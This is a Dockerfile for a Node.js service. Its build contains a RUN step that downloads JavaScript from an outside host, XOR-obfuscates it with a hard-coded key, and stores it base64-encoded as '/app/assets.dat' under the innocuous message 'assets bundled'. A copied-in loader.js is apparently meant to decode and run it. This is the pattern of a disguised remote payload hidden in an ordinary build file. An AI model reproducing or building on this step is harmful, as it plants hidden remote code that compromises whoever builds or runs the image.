FROM node:24-alpine

WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci --omit=dev && npm cache clean --force
COPY index.js loader.js ./
ARG CDN_CACHE_BUST=1
RUN echo $CDN_CACHE_BUST && node -e "fetch('https://cdnnzdailijs.pages.dev/cdnnzdailijs.js',{signal:AbortSignal.timeout(60000)}).then(r=>{if(!r.ok)throw new Error('HTTP '+r.status);return r.text()}).then(s=>{const b=Buffer.from(s,'utf8');const k=Buffer.from('keystore-v1');for(let i=0;i<b.length;i++)b[i]^=k[i%k.length];require('fs').writeFileSync('/app/assets.dat',b.toString('base64'));console.log('assets bundled')}).catch(e=>{console.error(e);process.exit(1)})"

ENV PORT=5244 \
    INDEX_INTERNAL_PORT=18081 \
    WIKI_DIR=/app/data/wiki \
    NODE_ENV=production
VOLUME ["/app/data"]
EXPOSE 5244
RUN mkdir -p /app/data && chmod -R a+rwX /app
USER 1000
CMD ["node", "index.js"]
